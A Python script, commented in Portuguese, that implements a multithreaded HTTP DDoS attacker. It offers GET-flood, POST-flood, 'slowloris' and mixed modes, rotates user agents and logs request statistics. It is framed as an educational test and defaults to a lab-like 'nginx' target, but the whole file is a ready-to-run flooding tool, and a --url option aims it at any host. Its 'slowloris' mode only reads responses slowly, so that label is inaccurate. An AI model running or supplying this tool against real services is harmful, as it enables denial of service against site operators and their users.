#!/usr/bin/env python3
"""
Atacante DDoS com múltiplos padrões de ataque
Simula diferentes tipos de ataques para teste educacional
"""

import argparse
import logging
import time
import threading
import random
import requests
from urllib.parse import urljoin
import json

# Configurar logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

class PatternAttacker:
    def __init__(self, target_url, pattern="flood", duration=60, threads=10):
        self.target_url = target_url
        self.pattern = pattern
        self.duration = duration
        self.threads = threads
        self.start_time = None
        self.stats = {
            'requests_sent': 0,
            'successful': 0,
            'failed': 0,
            'status_codes': {}
        }
        self.stop_event = threading.Event()
        
    def get_user_agents(self):
        """Lista de user agents para variar as requisições"""
        return [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:91.0) Gecko/20100101',
            'curl/7.68.0',
            'Python-requests/2.25.1',
            'PostmanRuntime/7.28.4'
        ]
    
    def flood_attack(self):
        """Ataque de flood tradicional - requisições GET rápidas"""
        session = requests.Session()
        session.headers.update({'User-Agent': random.choice(self.get_user_agents())})
        
        while not self.stop_event.is_set():
            try:
                response = session.get(self.target_url, timeout=5)
                self.stats['requests_sent'] += 1
                
                if response.status_code == 200:
                    self.stats['successful'] += 1
                else:
                    self.stats['failed'] += 1
                    
                status = response.status_code
                self.stats['status_codes'][status] = self.stats['status_codes'].get(status, 0) + 1
                
            except Exception:
                self.stats['requests_sent'] += 1
                self.stats['failed'] += 1
                
            time.sleep(0.01)  # Pequena pausa para não sobrecarregar completamente
    
    def slowloris_attack(self):
        """Ataque Slowloris - conexões lentas que ficam abertas"""
        session = requests.Session()
        session.headers.update({
            'User-Agent': random.choice(self.get_user_agents()),
            'Connection': 'keep-alive'
        })
        
        while not self.stop_event.is_set():
            try:
                # Fazer requisição com timeout longo para manter conexão aberta
                response = session.get(self.target_url, timeout=30, stream=True)
                self.stats['requests_sent'] += 1
                
                # Ler dados lentamente para manter conexão
                for chunk in response.iter_content(chunk_size=1):
                    if self.stop_event.is_set():
                        break
                    time.sleep(0.1)  # Leitura muito lenta
                    
                if response.status_code == 200:
                    self.stats['successful'] += 1
                else:
                    self.stats['failed'] += 1
                    
                status = response.status_code
                self.stats['status_codes'][status] = self.stats['status_codes'].get(status, 0) + 1
                
            except Exception:
                self.stats['requests_sent'] += 1
                self.stats['failed'] += 1
                
            time.sleep(1)  # Pausa entre tentativas de conexão
    
    def post_flood_attack(self):
        """Ataque de flood com requisições POST"""
        session = requests.Session()
        session.headers.update({
            'User-Agent': random.choice(self.get_user_agents()),
            'Content-Type': 'application/json'
        })
        
        while not self.stop_event.is_set():
            try:
                # Dados aleatórios para POST
                data = {
                    'id': random.randint(1, 10000),
                    'data': 'x' * random.randint(100, 1000),
                    'timestamp': time.time()
                }
                
                response = session.post(self.target_url, json=data, timeout=5)
                self.stats['requests_sent'] += 1
                
                if response.status_code in [200, 201]:
                    self.stats['successful'] += 1
                else:
                    self.stats['failed'] += 1
                    
                status = response.status_code
                self.stats['status_codes'][status] = self.stats['status_codes'].get(status, 0) + 1
                
            except Exception:
                self.stats['requests_sent'] += 1
                self.stats['failed'] += 1
                
            time.sleep(0.05)  # Pausa ligeiramente maior para POSTs
    
    def mixed_attack(self):
        """Ataque misto - combina diferentes padrões"""
        patterns = [self.flood_attack, self.post_flood_attack]
        
        # Escolher padrão aleatoriamente para cada thread
        pattern = random.choice(patterns)
        pattern()
    
    def run_attack(self):
        """Executar o ataque com o padrão especificado"""
        logger.info(f"Iniciando ataque padrão '{self.pattern}' em {self.target_url}")
        logger.info(f"Threads: {self.threads} | Duração: {self.duration}s")
        
        self.start_time = time.time()
        
        # Selecionar função de ataque baseada no padrão
        attack_functions = {
            'flood': self.flood_attack,
            'slowloris': self.slowloris_attack,
            'postflood': self.post_flood_attack,
            'mixed': self.mixed_attack
        }
        
        attack_func = attack_functions.get(self.pattern, self.flood_attack)
        
        # Criar e iniciar threads
        threads = []
        for i in range(self.threads):
            thread = threading.Thread(target=attack_func)
            thread.daemon = True
            threads.append(thread)
            thread.start()
        
        # Aguardar duração especificada
        time.sleep(self.duration)
        self.stop_event.set()
        
        # Aguardar threads terminarem
        for thread in threads:
            thread.join(timeout=5)
        
        elapsed = time.time() - self.start_time
        
        # Exibir estatísticas
        logger.info("Estatísticas do Ataque:")
        logger.info(f"  Padrão: {self.pattern}")
        logger.info(f"  Duração: {elapsed:.2f}s")
        logger.info(f"  Requisições enviadas: {self.stats['requests_sent']}")
        logger.info(f"  Sucessos: {self.stats['successful']}")
        logger.info(f"  Falhas: {self.stats['failed']}")
        logger.info(f"  RPS: {self.stats['requests_sent']/elapsed:.2f}")
        logger.info(f"  Códigos de status: {json.dumps(self.stats['status_codes'], indent=2)}")

if __name__ == "__main__":
    import os
    
    # Ler parâmetros de variáveis de ambiente ou usar padrões
    target_host = os.getenv('TARGET_HOST', 'nginx')
    target_port = os.getenv('TARGET_PORT', '80')
    target_endpoint = os.getenv('TARGET_ENDPOINT', '/api/v1/data')
    duration = int(os.getenv('ATTACK_DURATION', '60'))
    threads = int(os.getenv('THREADS', '10'))
    pattern = os.getenv('ATTACK_PATTERN', 'flood')
    
    # Parse argumentos da linha de comando
    parser = argparse.ArgumentParser(description='Atacante DDoS com Múltiplos Padrões')
    parser.add_argument('--host', default=target_host)
    parser.add_argument('--port', default=target_port)
    parser.add_argument('--endpoint', default=target_endpoint)
    parser.add_argument('--duration', type=int, default=duration)
    parser.add_argument('--threads', type=int, default=threads)
    parser.add_argument('--pattern', choices=['flood', 'slowloris', 'postflood', 'mixed'], 
                        default=pattern, help='Padrão de ataque')
    parser.add_argument('--url', help='URL completa do alvo (substitui host/port/endpoint)')
    
    args = parser.parse_args()
    
    # Construir URL do alvo
    if args.url:
        target_url = args.url
    else:
        target_url = f"http://{args.host}:{args.port}{args.endpoint}"
    
    attacker = PatternAttacker(target_url, args.pattern, args.duration, args.threads)
    attacker.run_attack()
